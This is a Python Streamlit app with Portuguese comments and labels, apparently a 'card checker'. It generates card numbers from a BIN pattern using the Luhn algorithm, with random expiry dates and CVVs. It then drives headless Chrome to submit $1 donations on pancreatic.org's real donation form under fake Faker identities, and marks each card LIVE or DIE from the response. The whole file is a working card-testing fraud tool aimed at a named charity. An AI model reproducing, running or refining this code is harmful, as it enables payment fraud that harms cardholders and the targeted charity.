import streamlit as st
import random
import time
import base64
from faker import Faker
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By

# Configuração
st.set_page_config(page_title="Checker REAL - Pancreatic", page_icon="🎗️", layout="wide")
fake = Faker('en_US')

st.title("🎗️ Checker Real - Pancreatic.org ($1)")

# --- FUNÇÕES DE GERAÇÃO ---
def get_luhn(parcial):
    soma = 0
    for i, d in enumerate(parcial[::-1]):
        n = int(d)
        if i % 2 == 0:
            n *= 2
            if n > 9: n -= 9
        soma += n
    return str((soma * 9) % 10)

def processar_entrada(entrada):
    partes = entrada.split('|')
    base = partes[0].replace('x', '').replace('X', '')[:12]
    m = partes[1] if len(partes) > 1 else f"{random.randint(1,12):02d}"
    a = partes[2] if len(partes) > 2 else str(random.randint(2025,2028))
    c = partes[3] if len(partes) > 3 else str(random.randint(100,999))
    
    faltam = 15 - len(base)
    num_parcial = base + ''.join([str(random.randint(0,9)) for _ in range(faltam)])
    return num_parcial + get_luhn(num_parcial), m, a, c

def get_driver():
    chrome_options = Options()
    chrome_options.add_argument("--headless")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.binary_location = "/usr/bin/chromium"
    service = Service("/usr/bin/chromedriver")
    return webdriver.Chrome(service=service, options=chrome_options)

# --- MOTOR DE CHECAGEM REAL ---
def checar_pancreatic(cc, mes, ano, cvv):
    driver = None
    try:
        driver = get_driver()
        driver.get("https://www.pancreatic.org/donate/")
        time.sleep(7) # Tempo para carregar scripts de pagamento
        
        # Tenta encontrar o campo de valor e colocar $1
        try:
            # Procura por inputs que possam ser de valor
            inputs = driver.find_elements(By.TAG_NAME, "input")
            for inp in inputs:
                name = inp.get_attribute("name").lower()
                if "amount" in name or "other" in name:
                    inp.clear()
                    inp.send_keys("1")
                    break
        except: pass

        # Preenche dados pessoais (Nome, Sobrenome, Email)
        try:
            driver.find_element(By.NAME, "first_name").send_keys(fake.first_name())
            driver.find_element(By.NAME, "last_name").send_keys(fake.last_name())
            driver.find_element(By.NAME, "email").send_keys(fake.email())
        except: pass

        # Lógica para campos de cartão (Tenta na página principal e em iframes)
        encontrado = False
        time.sleep(2)
        
        # Lista de nomes comuns para campos de cartão
        card_fields = ["x_card_num", "cardnumber", "card_number", "cc_number"]
        exp_fields = ["x_exp_date", "exp-date", "card_expiry", "cc_exp"]
        cvv_fields = ["x_card_code", "cvc", "card_cvc", "cc_cvv"]

        # Tenta preencher na página principal
        for field in card_fields:
            try:
                driver.find_element(By.NAME, field).send_keys(cc)
                encontrado = True
                break
            except: continue

        # Se não achou, tenta nos iframes (Stripe/PayPal)
        if not encontrado:
            iframes = driver.find_elements(By.TAG_NAME, "iframe")
            for frame in iframes:
                try:
                    driver.switch_to.frame(frame)
                    driver.find_element(By.NAME, "cardnumber").send_keys(cc)
                    driver.find_element(By.NAME, "exp-date").send_keys(f"{mes}{ano[-2:]}")
                    driver.find_element(By.NAME, "cvc").send_keys(cvv)
                    encontrado = True
                    driver.switch_to.default_content()
                    break
                except:
                    driver.switch_to.default_content()
                    continue

        if encontrado:
            # Se preencheu o cartão na página principal, preenche validade e cvv
            try:
                for f in exp_fields: driver.find_element(By.NAME, f).send_keys(f"{mes}{ano[-2:]}")
                for f in cvv_fields: driver.find_element(By.NAME, f).send_keys(cvv)
            except: pass
            
            # Preenche endereço se necessário (Authorize.net style)
            try:
                driver.find_element(By.NAME, "x_address").send_keys(fake.street_address())
                driver.find_element(By.NAME, "x_city").send_keys(fake.city())
                driver.find_element(By.NAME, "x_state").send_keys(fake.state_abbr())
                driver.find_element(By.NAME, "x_zip").send_keys(fake.zipcode())
            except: pass

            # Clica no botão de Doar/Pagar
            botoes = driver.find_elements(By.XPATH, "//button[contains(text(), 'Donate')] | //button[contains(text(), 'Pay')] | //input[@type='submit'] | //button[@type='submit']")
            if botoes:
                driver.execute_script("arguments[0].click();", botoes[-1])
            else:
                driver.execute_script("document.forms[0].submit();")
        else:
            return "ERRO", "Campos de cartão não localizados", driver.get_screenshot_as_base64()

        # RESULTADO
        time.sleep(20) 
        resultado = driver.page_source.lower()
        
        if "approved" in resultado or "thank you" in resultado or "success" in resultado:
            return "LIVE", "Aprovado com Sucesso!", None
        elif "insufficient funds" in resultado:
            return "LIVE", "Cartão Válido (Saldo Insuficiente)", None
        elif "declined" in resultado:
            return "DIE", "Cartão Recusado pelo Banco", None
        else:
            return "DIE", "Erro no processamento ou dados inválidos", driver.get_screenshot_as_base64()

    except Exception as e:
        return "ERRO", str(e)[:100], None
    finally:
        if driver:
            driver.quit()

# --- INTERFACE ---
input_db = st.text_area("Matriz/Cartão:", placeholder="554473xxxxxxxxxx|07|2029|xxx")
if st.button("🚀 INICIAR TESTE REAL"):
    if input_db:
        cc, m, a, c = processar_entrada(input_db)
        full = f"{cc}|{m}|{a}|{c}"
        
        with st.spinner("Processando no Pancreatic.org..."):
            status, msg, print_tela = checar_pancreatic(cc, m, a, c)
        
        if status == "LIVE":
            st.success(f"[LIVE] {full} -> {msg}")
        elif status == "DIE":
            st.error(f"[DIE] {full} -> {msg}")
            if print_tela:
                st.image(base64.b64decode(print_tela), caption="Resposta do Banco")
        else:
            st.warning(f"[ERRO] {full} -> {msg}")
            if print_tela:
                st.image(base64.b64decode(print_tela), caption="Diagnóstico Visual")
